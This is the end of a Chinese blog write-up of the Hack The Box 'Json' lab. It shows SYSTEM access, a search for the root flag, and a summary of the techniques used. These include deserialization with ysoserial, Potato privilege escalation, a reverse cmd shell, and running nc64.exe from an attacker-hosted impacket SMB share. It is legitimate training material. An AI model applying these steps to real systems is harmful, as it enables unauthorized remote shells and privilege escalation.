拿到了nt authority\system

![image-20260912163730537](./images/24.webp)

```bash
 Directory of c:\Users

03/17/2021  11:00 AM    <DIR>          .
03/17/2021  11:00 AM    <DIR>          ..
05/22/2019  04:52 PM    <DIR>          .NET v2.0
05/22/2019  04:52 PM    <DIR>          .NET v2.0 Classic
05/22/2019  04:52 PM    <DIR>          .NET v4.5
05/22/2019  04:52 PM    <DIR>          .NET v4.5 Classic
03/17/2021  11:01 AM    <DIR>          Administrator
05/22/2019  04:52 PM    <DIR>          Classic .NET AppPool
08/22/2013  11:39 AM    <DIR>          Public
05/22/2019  05:37 PM    <DIR>          superadmin
05/22/2019  05:07 PM    <DIR>          userpool
               0 File(s)              0 bytes
              11 Dir(s)   4,614,836,224 bytes free

c:\Users>
```

有三个用户，superadmin,Administrator,userpool:

```bash
dir /s /b c:\users\superadmin\*.txt

c:\users\superadmin\Desktop\root.txt
```

![image-20260912164715071](./images/25.webp)

/s递归搜索，/b只显示文件名

![image-20260912164836605](./images/26.webp)

## 总结

涉及到的知识面，nmap对于信息探测，smb服务信息探测，nxc使用，rpc协议,rpcclient，js混淆，js代码审计，js反序列化，cmd的命令（dir 递归搜索，type读取文件，反弹cmd shell,systeminfo,whoami /prvi查看权限）,smb文件传输（copy）,smb远程文件执行（`\\10.10.15.22\qingshu\nc64.exe`）,本地土豆提权，enum4linux使用，`sudo impacket-smbserver qingshu . -smb2support`开启smb服务（-smb2support开启远程程序执行），ysoserial反序列化工具使用，ftp使用。rlwrap配合nc的使用。

![image-20260912165545695](./images/27.webp)

[HTB Json 靶机](https://grrchmy.cn/2026/09/12/htb-json-ba-ji/)
<https://grrchmy.cn/2026/09/12/htb-json-ba-ji/>

作者
:   清屿

发布于
:   2026年9月12日

更新于
:   2026年9月12日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
